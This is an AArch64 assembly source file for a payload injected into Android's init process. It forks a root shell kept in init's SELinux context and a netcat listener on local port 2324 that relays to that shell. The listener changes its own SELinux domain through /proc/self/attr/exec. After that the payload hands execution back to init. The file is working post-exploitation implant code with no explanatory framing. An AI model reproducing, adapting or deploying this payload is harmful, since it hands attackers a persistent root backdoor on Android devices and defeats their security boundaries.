    .arch armv8-a

    .include "include.inc"

    .global payload_data
    .global payload_start
    .global payload_end
    .global payload_len
    .global payload_first_inst_copy

    .data
    .balign 4

payload_data:

mutex_file:
    .asciz "/dev/df2"
shell_ctx:
    .asciz "u:r:shell:s0"
shell_ctx_end:
attr_exec:
    .asciz "/proc/self/attr/exec"
sh_path:
    .asciz "/system/bin/sh"
sh_name:
    .asciz "sh"
dash_l:
    .asciz "-l"
dash_c:
    .asciz "-c"
relay_cmd:
    .asciz "exec /system/bin/toybox nc -s 127.0.0.1 -p 2324 -L /system/bin/sh -c 'exec /system/bin/toybox nc -f /dev/fd/30'"
env_path:
    .asciz "PATH=/system/bin:/system/xbin:/vendor/bin"

    .balign 4

payload_start:
    stp x0, x1, [sp, #-16]!
    stp x2, x3, [sp, #-16]!
    stp x4, x5, [sp, #-16]!
    stp x6, x7, [sp, #-16]!
    stp x8, x9, [sp, #-16]!
    stp x26, x27, [sp, #-16]!
    stp x28, x29, [sp, #-16]!
    str x30, [sp, #-16]!

    // Only the init main thread may run the payload.
    mov x8, SYS_getuid
    svc 0
    cbnz w0, return

    mov x8, SYS_gettid
    svc 0
    cmp w0, 1
    bne return

    // One-shot mutex for the new variant.
    mov x0, -100
    adr x1, mutex_file
    movl x2, (O_CREAT|O_EXCL|O_CLOEXEC)
    mov x3, xzr
    mov x8, #SYS_openat
    svc 0
    tbnz w0, #31, return
    mov x8, #SYS_close
    svc 0

    // Create a socketpair: sv[0] for the init-domain shell, sv[1] for
    // the shell-domain TCP relay.
    sub sp, sp, #32
    mov x0, #AF_UNIX
    mov x1, #SOCK_STREAM
    mov x2, xzr
    mov x3, sp
    mov x8, #SYS_socketpair
    svc 0
    cbnz w0, sv_fail

    // Fork the init-domain shell.
    mov x0, #SIGCHLD
    mov x1, xzr
    mov x2, xzr
    mov x3, xzr
    mov x4, xzr
    mov x8, #SYS_clone
    svc 0
    cbz w0, init_shell_child
    tbnz w0, #31, sv_cleanup

    // Fork the shell-domain relay.
    mov x0, #SIGCHLD
    mov x1, xzr
    mov x2, xzr
    mov x3, xzr
    mov x4, xzr
    mov x8, #SYS_clone
    svc 0
    cbz w0, relay_child
    tbnz w0, #31, sv_cleanup

    // Init main thread: close both ends and return to init.
    ldr w0, [sp]
    mov x8, #SYS_close
    svc 0
    ldr w0, [sp, #4]
    mov x8, #SYS_close
    svc 0
    add sp, sp, #32
    b return

sv_fail:
    add sp, sp, #32
    b return

sv_cleanup:
    ldr w0, [sp]
    mov x8, #SYS_close
    svc 0
    ldr w0, [sp, #4]
    mov x8, #SYS_close
    svc 0
    add sp, sp, #32
    b return

init_shell_child:
    ldr w10, [sp]
    ldr w11, [sp, #4]

    // Keep only sv[0] and make it the shell's stdin/stdout/stderr.
    mov w0, w11
    mov x8, #SYS_close
    svc 0

    mov w0, w10
    mov x1, xzr
    mov x2, xzr
    mov x8, #SYS_dup3
    svc 0

    mov w0, w10
    mov x1, #1
    mov x2, xzr
    mov x8, #SYS_dup3
    svc 0

    mov w0, w10
    mov x1, #2
    mov x2, xzr
    mov x8, #SYS_dup3
    svc 0

    mov w0, w10
    mov x8, #SYS_close
    svc 0

    // execve("/system/bin/sh", ["sh", "-l", NULL], envp) without a
    // domain transition, so the shell remains in init's context.
    sub sp, sp, #64
    adr x0, sh_name
    str x0, [sp]
    adr x0, dash_l
    str x0, [sp, #8]
    str xzr, [sp, #16]

    adr x0, env_path
    str x0, [sp, #32]
    str xzr, [sp, #40]

    adr x0, sh_path
    mov x1, sp
    add x2, sp, #32
    mov x8, #SYS_execve
    svc 0
    b myexit

relay_child:
    ldr w10, [sp]
    ldr w11, [sp, #4]

    // Keep only sv[1], duplicated to a fixed high descriptor.
    mov w0, w10
    mov x8, #SYS_close
    svc 0

    mov w0, w11
    mov x1, #30
    mov x2, xzr
    mov x8, #SYS_dup3
    svc 0

    mov w0, w11
    mov x8, #SYS_close
    svc 0

    // The relay listener must run in the shell domain to open TCP.
    mov x0, -100
    adr x1, attr_exec
    movl x2, (O_WRONLY|O_CLOEXEC)
    mov x8, #SYS_openat
    svc 0
    adr x1, shell_ctx
    mov x2, shell_ctx_end - shell_ctx
    mov x8, #SYS_write
    svc 0

    // execve("/system/bin/sh", ["sh", "-c", relay_cmd, NULL], envp)
    sub sp, sp, #64
    adr x0, sh_name
    str x0, [sp]
    adr x0, dash_c
    str x0, [sp, #8]
    adr x0, relay_cmd
    str x0, [sp, #16]
    str xzr, [sp, #24]

    adr x0, env_path
    str x0, [sp, #32]
    str xzr, [sp, #40]

    adr x0, sh_path
    mov x1, sp
    add x2, sp, #32
    mov x8, #SYS_execve
    svc 0
    b myexit

myexit:
    mov x0, #1
    mov x8, #SYS_exit
    svc 0

return:
    ldr x30, [sp], #16
    ldp x28, x29, [sp], #16
    ldp x26, x27, [sp], #16
    ldp x8, x9, [sp], #16
    ldp x6, x7, [sp], #16
    ldp x4, x5, [sp], #16
    ldp x2, x3, [sp], #16
    ldp x0, x1, [sp], #16

payload_first_inst_copy:
    stp x29, x30, [sp, #-32]!
    b payload_end

payload_end:
payload_len:
    .word payload_end - payload_data
